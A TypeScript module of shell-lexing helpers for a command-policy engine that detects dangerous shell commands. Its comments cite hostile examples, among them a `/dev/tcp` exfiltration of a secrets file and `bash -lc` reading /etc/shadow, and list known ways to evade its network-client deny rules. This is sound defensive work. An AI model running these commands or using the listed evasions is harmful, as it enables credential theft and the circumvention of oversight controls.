// Best-effort shell lexing primitives shared by the shell-command detectors and
// policy engine: quote stripping, whitespace tokenization, command-separator
// segmentation, executable-basename normalization, and effective-argv[0]
// resolution (keyword/wrapper stripping). Pure string walks — no
// operator-precedence parsing, subshell, or backslash-escape handling — just
// enough to isolate command positions and inspect argv[0]/flags. Split out of
// shell-detectors.ts because the policy engine needs them too;
// shell-detectors.ts re-exports the three primitives its callers import so no
// consumer import path changes.

import { SHELL_KEYWORD_PREFIXES, SHELL_WRAPPER_PREFIXES, WRAPPER_VALUE_OPTIONS } from "./shell-rules.js";

/** How a lexer reads a backslash. POSIX shells escape with it: outside quotes
 *  it makes the next character literal, inside double quotes it escapes `"`,
 *  `\`, `$` and a backtick. Off by default, because the same lexers read
 *  PowerShell and cmd lines, where `"C:\dir\"` is a path and a closing quote.
 *  TB2 schemelike-metacircular-eval, 2026-10-28: `python3 -c "s = \"\"\"((eq?
 *  …"` closed its quote at the first `\"`, and `((eq?` read as a subshell. */
export interface LexOptions { posixEscapes?: boolean }

/** At `i`, a backslash the lexer must take with the character after it. */
function escapeAt(text: string, i: number, quote: string | null, opts: LexOptions): boolean {
  if (!opts.posixEscapes || text[i] !== "\\" || quote === "'") return false;
  return quote === null || /["\\$`]/.test(text[i + 1] ?? "");
}

// Remove the contents of single- and double-quoted spans (and the quotes)
// so shell separators that are literal inside an argument — e.g. the `;` in
// `python -c "a; b"` — aren't mistaken for command chaining. A comment goes
// too, as in shellSegments: its apostrophe opens no quote.
export function stripQuotedSpans(command: string, opts: LexOptions = {}): string {
  let out = "";
  let quote: string | null = null;
  for (let i = 0; i < command.length; i++) {
    const c = command[i];
    if (!quote && c === "#" && (i === 0 || /[\s;&|(]/.test(command[i - 1]))) {
      const nl = command.indexOf("\n", i);
      i = (nl < 0 ? command.length : nl) - 1;
      continue;
    }
    if (escapeAt(command, i, quote, opts)) {
      if (!quote) out += command.slice(i, i + 2);
      i++;
    } else if (quote) {
      if (c === quote) quote = null;
    } else if (c === '"' || c === "'") {
      quote = c;
    } else {
      out += c;
    }
  }
  return out;
}

/** Stands in for a `<` or `>` that sat inside quotes. */
const QUOTED_REDIRECT_MASK = "\u0001";

// The command with every `<` and `>` inside a single- or double-quoted span
// replaced by QUOTED_REDIRECT_MASK, everything else kept, quotes included. The
// lexers strip quotes before a walk sees a word, so `sed 's/x/<L>/g'` and
// `node -e "a=>b"` would otherwise read as redirects to `/g` and `b`. A caller
// that judges every redirect target walks this instead. A redirect inside a
// quoted `"$(…)"` is masked too: missed, never invented.
export function maskQuotedRedirects(command: string, opts: LexOptions = {}): string {
  let out = "";
  let quote: string | null = null;
  for (let i = 0; i < command.length; i++) {
    const c = command[i];
    if (escapeAt(command, i, quote, opts)) {
      out += command.slice(i, i + 2);
      i++;
      continue;
    }
    if (quote) {
      if (c === quote) quote = null;
      out += quote && (c === "<" || c === ">") ? QUOTED_REDIRECT_MASK : c;
    } else {
      if (c === '"' || c === "'") quote = c;
      out += c;
    }
  }
  return out;
}

// Split a command segment into whitespace-delimited tokens, treating a
// single- or double-quoted span as one opaque token (so the inline script body
// in `perl -e 'use Socket; ...'` is a single token, not the chain-breaking
// words inside it). Quote characters are stripped from the emitted token. An
// unquoted redirect operator ends the word before it, as bash reads it:
// `cat secrets.env>/dev/tcp/h/p` is `secrets.env` then a redirection, while
// `2>&1` keeps its fd digits and `$((1<<2))` stays arithmetic. Good enough for
// argv[0]/flag inspection — full shell word-splitting is not needed.
export function tokenizeCommand(segment: string): string[] {
  const tokens: string[] = [];
  let cur = "";
  let quote: string | null = null;
  let inToken = false;
  for (const c of segment) {
    if (quote) {
      if (c === quote) quote = null;
      else cur += c;
      inToken = true;
    } else if (c === '"' || c === "'") {
      quote = c;
      inToken = true;
    } else if (/\s/.test(c)) {
      if (inToken) { tokens.push(cur); cur = ""; inToken = false; }
    } else {
      if ((c === "<" || c === ">") && gluedWordBefore(cur)) { tokens.push(cur); cur = ""; }
      cur += c;
      inToken = true;
    }
  }
  if (inToken) tokens.push(cur);
  return tokens;
}

/** `cur` is a word a redirect operator glued onto: not empty, not the
 *  operator's own fd digits (`2`, `3<` of `3<>`) or a `&`, not more
 *  operator, and not inside an open parenthesis (arithmetic or a
 *  substitution, read elsewhere). */
function gluedWordBefore(cur: string): boolean {
  if (!cur || /^\d*(?:&|[<>&|]*)$/.test(cur)) return false;
  return cur.split("(").length <= cur.split(")").length;
}

// Split a command into its top-level shell segments on the separators that
// start a NEW command: `|`, `;`, `&&`, `||`, `&`, and a raw newline. Quote-aware
// (mirrors tokenizeCommand's quote-state walk) so a separator LITERAL inside a
// quoted span is not a split point — `echo "a; b"` and `git commit -m "x; y"`
// each stay ONE segment. Used by the write-ban inline-eval scan so a chained
// interpreter (`echo hi; python -c "…"`, `true && python -c "…"`, a
// newline-chained pair) can't escape by hiding behind a non-`|` separator.
// Best-effort like the rest of this module: no operator-precedence parsing,
// subshell/backslash-escape handling — enough to isolate each command position.
export function splitShellSegments(command: string, opts: LexOptions = {}): string[] {
  return shellSegments(command, opts).map((s) => s.text);
}

/** The separator that PRECEDED a segment (null for the first). `|&` is bash's
 *  pipe-with-stderr, so it is a pipe, not a pipe followed by a background `&`. */
export type SegmentJoin = "|" | "|&" | "||" | "&&" | ";" | "&" | "\n";
export interface ShellSegment { text: string; after: SegmentJoin | null }

/**
 * Where the arithmetic `$(( … ))` or `(( … ))` opening at `i` ends (the index
 * just past its `))`), or -1 when none opens there. Inside one, `|`, `&`,
 * `||`, `&&`, `<<` and `(` are operators on numbers: `$(( (1<<31)|(1<<30) ))`
 * runs no command (TB2 circuit-fibsqrt, 2026-10-28, refused as a subshell after
 * the split at its `|`). It is arithmetic only if its parentheses balance and
 * the last two close together; bash reads `$(( (cmd) ) )` as a command
 * substitution of a subshell, and so is -1 here.
 */
export function arithmeticSpanEnd(command: string, i: number): number {
  const first = command.startsWith("$((", i) ? i + 1 : command.startsWith("((", i) ? i : -1;
  if (first === -1) return -1;
  const close = closingParens(command).get(first);
  return close !== undefined && command[close - 1] === ")" ? close + 1 : -1;
}

/** Where each `(` of a command closes, counted without regard to quotes. The
 *  last command's are kept: every `(` of one asks, and a scan each made a run
 *  of them quadratic. */
let paired: { command: string; closes: Map<number, number> } = { command: "", closes: new Map() };
function closingParens(command: string): Map<number, number> {
  if (paired.command === command) return paired.closes;
  const closes = new Map<number, number>();
  const open: number[] = [];
  for (let j = 0; j < command.length; j++) {
    if (command[j] === "(") open.push(j);
    else if (command[j] === ")" && open.length > 0) closes.set(open.pop()!, j);
  }
  paired = { command, closes };
  return closes;
}

/** splitShellSegments, keeping which separator started each segment — a rule
 *  about what a command is PIPED into needs to know it was a pipe. A `#` that
 *  starts a word comments out the rest of its line, in bash and PowerShell
 *  alike, and is left out of the segment: read as words, the apostrophe in `#
 *  there's a bug` opened a quote that swallowed the commands after it (TB2
 *  feal-linear-cryptanalysis, 2026-10-28, where it hid a heredoc's command and
 *  the C file it wrote was judged as a shell script). */
export function shellSegments(command: string, opts: LexOptions = {}): ShellSegment[] {
  const segments: ShellSegment[] = [];
  let cur = "";
  let after: SegmentJoin | null = null;
  let quote: string | null = null;
  // Whether this segment holds anything yet. Asked of `cur`, it would copy the
  // whole segment at every `(`.
  let blank = true;
  const cut = (join: SegmentJoin) => { segments.push({ text: cur, after }); cur = ""; after = join; blank = true; };
  for (let i = 0; i < command.length; i++) {
    const c = command[i];
    if (escapeAt(command, i, quote, opts)) {
      cur += command.slice(i, i + 2);
      blank = false;
      i++;
      continue;
    }
    if (!quote && c === "#" && (i === 0 || /[\s;&|(]/.test(command[i - 1]))) {
      const nl = command.indexOf("\n", i);
      i = (nl < 0 ? command.length : nl) - 1;
      continue;
    }
    if (quote) {
      cur += c;
      if (c === quote) quote = null;
      continue;
    }
    if (c === '"' || c === "'") {
      quote = c;
      cur += c;
      blank = false;
      continue;
    }
    // `$(( … ))` anywhere, `(( … ))` where a command starts: one word.
    const arithmetic = c === "$" || (c === "(" && command[i + 1] === "(" && blank) ? arithmeticSpanEnd(command, i) : -1;
    if (arithmetic > 0) {
      cur += command.slice(i, arithmetic);
      blank = false;
      i = arithmetic - 1;
      continue;
    }
    const next = command[i + 1];
    if ((c === "&" && next === "&") || (c === "|" && (next === "|" || next === "&"))) {
      cut((c + next) as SegmentJoin);
      i++; // consume the second operator char
      continue;
    }
    // `2>&1`, `<&0`, `&>log`: the `&` belongs to a redirection, not a
    // background operator — `git push origin main 2>&1` is ONE command.
    const prev = command[i - 1];
    if (c === "&" && (prev === ">" || prev === "<" || next === ">")) {
      cur += c;
      blank = false;
      continue;
    }
    if (c === "|" || c === ";" || c === "&" || c === "\n") {
      cut(c as SegmentJoin);
      continue;
    }
    cur += c;
    if (blank && !/\s/.test(c)) blank = false;
  }
  segments.push({ text: cur, after });
  return segments;
}

// A PowerShell cmdlet, by its verb or its alias. A closed list: `apt-get` and
// `ssh-keygen` are programs bash starts, whose words bash has already read.
const CMDLET = /^(?:gc|sls|gci|gi|ri|ni|mi|rni|cpi|sl|sc|ac|(?:get|set|select|copy|move|rename|remove|new|add|clear|out|tee|test|resolve|split|join|push|pop|import|export|convertfrom|convertto|compare|measure|format|read|invoke|start)-[a-z]+)$/;

/**
 * A word a command takes as a path, spelled so Node's path rules place it where
 * the command opens it. A cmdlet (`bin`, an {@link execBasename}) opens its own
 * files and takes a backslash as the end of a folder's name on every system;
 * Node does on Windows alone, so off Windows `Remove-Item ..\..\x` was placed
 * inside the folder it climbs out of. Every rule that places a command's word
 * with `resolve` reads it through here. A word bash hands a program is left as
 * bash made it: there a backslash is part of the name. So is a path that starts
 * at a drive or a share (`C:\x`, `\\host\share`): it names a place on a Windows
 * machine, which no rule here can place, and it is reported as written.
 */
export function cmdletPath(bin: string, word: string): string {
  if (process.platform === "win32" || !CMDLET.test(bin) || /^(?:[a-z]:|\\\\)/i.test(word)) return word;
  return word.replace(/\\/g, "/");
}

// The basename of an executable token, lowercased, with any path prefix and a
// trailing Windows .exe removed. `/usr/bin/perl` → "perl", `Ruby.EXE` → "ruby".
// The python family collapses to a bare "python": `pythonw`, `python2`,
// `python3`, `python3.12`, `python.exe` all run the same inline `-c` eval, so
// the INTERP_EVAL_FLAGS table (keyed on "python") must match every spelling —
// otherwise `python3.12 -c "…"` / `pythonw -c "…"` escape the write-ban form
// refusal. Behavior-neutral for the other detectors: no python spelling appears
// in NETWORK_CLIENT_BINS / DANGEROUS_INVOKE_BINS / INTERP_ESCAPE_BINS.
export function execBasename(token: string): string {
  // A `(` glued to the word (`(dig x)`) opens a subshell; the word is the command.
  const base = token.replace(/^\(+/, "").replace(/^.*[\\/]/, "").toLowerCase().replace(/\.exe$/, "");
  if (/^python(?:w|\d+(?:\.\d+)*)?$/.test(base)) return "python";
  return base;
}

// A duration/number positional (`timeout 30s`, `nice 10`) or a `VAR=val`
// assignment (`env NODE_ENV=prod`) — a wrapper arg that can never be a command
// name, so consuming it can't hide a real invocation.
function isPositionalWrapperArg(t: string): boolean {
  return /^\d+(\.\d+)?[smhd]?$/.test(t) || /^[A-Za-z_][A-Za-z0-9_]*=/.test(t);
}

// Resolve a segment's REAL command basename by skipping leading shell keywords
// (then/do/else/elif) and command-modifier wrappers (env/time/xargs/timeout/…),
// then returning the basename of the first genuine command word (null if the
// segment is only keywords/wrappers). Keeps `then dig`, `env dig`, `timeout 5
// dig`, `xargs -I {} dig` resolving to the real bin so the argv[0] scans
// (the network-client rule / detectDangerousInvokeBin) DENY them once
// separators are relaxed under a confined backend.
//
// A wrapper's own args are skipped PRECISELY (not "skip until a non-flag"): a
// SHORT option that takes a DETACHED value (WRAPPER_VALUE_OPTIONS — `xargs -I
// {}`, `env -u NAME`, `timeout -s TERM`) consumes the option AND its value
// token, so the value ({} / NAME / TERM) isn't mistaken for the command; a
// glued `-I{}` / `-n10` / `-oL`, a no-value flag, a long `--preserve-status`, a
// duration/number positional, and `VAR=val` each consume just themselves; `--`
// ends option processing. This bounded map is why `time grep host /etc/hosts`
// stays ALLOWED (grep is the argv[0]; host is never reached) — a "scan every
// token" approach would false-block it on the dictionary word `host`.
//
// KNOWN LIMITATION (parked — NOT fully closable by string parsing): the
// argv[0]-only bins (dig/host/nslookup/getent/traceroute/mail + network
// clients) have no raw-string denylist backstop, so a wrapper/quoting/PATH
// trick can still evade — `\dig`, an unlisted busybox applet, a binary renamed
// on PATH, a long option with a detached value, or `sh -c "dig …"` whose `-c`
// body is a deliberately opaque quoted token (out of scope by design). The
// durable fix for egress under confinement is NETWORK-LAYER egress control at
// the sandbox/proxy, not shell parsing; this closes the realistic keyword/
// wrapper forms, not the ungameable general case.
export function resolveRealArgv0(tokens: string[]): string | null {
  const i = resolveRealArgv0Index(tokens);
  return i === null ? null : execBasename(tokens[i]);
}

// Sibling of resolveRealArgv0 that returns WHERE the real command word sits
// instead of just its basename — same walk, same wrapper knowledge, so the two
// can never disagree. A consumer that must inspect the COMMAND'S OWN flags needs
// the position, because a whole-segment flag scan cannot tell a wrapper's flag
// from the command's: `ionice -c 2 bash -c "…"` carries two `-c` and only the
// second (after the resolved index) introduces a re-parsed shell body. Returns
// null when the segment is only keywords/wrappers.
export function resolveRealArgv0Index(tokens: string[]): number | null {
  let i = 0;
  while (i < tokens.length) {
    // `NAME=value cmd` sets a variable for cmd; the command is the next word.
    // So does a `case` pattern (`a)`, `*.log|*.txt)`): the word after it runs.
    if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[i]) || /^[^()]*\)$/.test(tokens[i])) {
      i++;
      continue;
    }
    // `case WORD in`: the words up to `in` are the subject, not a command.
    if (tokens[i] === "case") {
      const inAt = tokens.indexOf("in", i);
      i = inAt < 0 ? tokens.length : inAt + 1;
      continue;
    }
    const base = execBasename(tokens[i]);
    if (SHELL_KEYWORD_PREFIXES.has(base)) {
      i++; // a keyword takes no args; the next token is the command position
      continue;
    }
    // `command -v nc` / `command -V gcc` only says where a name resolves, like
    // `which`; the names after it never run, so `command` is the command word.
    if (base === "command" && commandOnlyLooksUp(tokens.slice(i + 1))) return i;
    if (SHELL_WRAPPER_PREFIXES.has(base)) {
      const valueOpts = WRAPPER_VALUE_OPTIONS[base];
      i++;
      while (i < tokens.length) {
        const t = tokens[i];
        if (t === "--") { i++; break; } // end of options; next token is argv[0]
        if (t.startsWith("-")) {
          // Exact `-X` form of a value-taking option → also eat its detached
          // value. Glued (`-I{}`/`-n10`/`-oL`), no-value, and long options
          // carry no separate value token, so eat only the option itself.
          i += valueOpts && /^-[A-Za-z]$/.test(t) && valueOpts.has(t) ? 2 : 1;
          continue;
        }
        if (isPositionalWrapperArg(t)) { i++; continue; }
        break; // a real command word
      }
      continue;
    }
    return i;
  }
  return null;
}

// The options `command` takes are -p, -v and -V, clustered or not; with -v or
// -V among those before the first name, it prints instead of running.
function commandOnlyLooksUp(args: string[]): boolean {
  for (const a of args) {
    if (!/^-[pvV]+$/.test(a)) return false;
    if (/[vV]/.test(a)) return true;
  }
  return false;
}

// argv[0] basename → the flags whose VALUE the shell RE-PARSES as a command
// (`bash -c "…"`, `cmd /c "…"`, `powershell -Command "…"`). tokenizeCommand hands
// that body back as ONE quoted token, so every consumer that inspects tokens for
// verbs or paths is BLIND inside it and must re-lex the body itself. Lives here
// with the rest of the argv[0] knowledge because reading it correctly requires
// resolveRealArgv0Index — see isShellReparseFlag.
// Windows shells: the flag is spelled exactly, and they do NOT cluster options.
export const SHELL_REPARSE_FLAGS: Record<string, Set<string>> = {
  cmd: new Set(["/c", "/k"]),
  powershell: new Set(["-command", "-c"]), pwsh: new Set(["-command", "-c"]),
};

// POSIX shells CLUSTER short options, and they read the next word as the command
// string whenever `c` appears anywhere in the cluster — `-lc`, `-ic`, `-cx`,
// `-exc` all behave exactly like `-c`. An exact `-c` lookup missed every one of
// them, which left `bash -lc "cat /etc/shadow"` unseen (2026-07-27). The `c` is
// matched case-sensitively: `-C` is noclobber, a different flag, and `--norc` is
// not a cluster at all (the second `-` stops the match).
const POSIX_REPARSE_SHELLS = new Set(["bash", "sh", "zsh", "dash", "ksh", "ash"]);
const POSIX_CLUSTERED_COMMAND_FLAG = /^-[a-zA-Z]*c[a-zA-Z]*$/;

// Does `token` introduce a re-parsed command body for the shell `verb`? Flags
// compare LOWERCASED (`-Command` / `/C` are case-insensitive on Windows). Callers
// MUST resolve `verb` with resolveRealArgv0Index (so a wrapper — `env bash -c
// "…"`, `timeout 5 sh -c "…"` — does not shift the shell out of argv[0] and hide
// the body) and MUST only test tokens at positions AFTER that index (so a
// wrapper's own `-c` — `ionice -c 2 bash -c "…"` — is never mistaken for one).
export function isShellReparseFlag(verb: string, token: string): boolean {
  if (POSIX_REPARSE_SHELLS.has(verb)) return POSIX_CLUSTERED_COMMAND_FLAG.test(token);
  return SHELL_REPARSE_FLAGS[verb]?.has(token.toLowerCase()) === true;
}
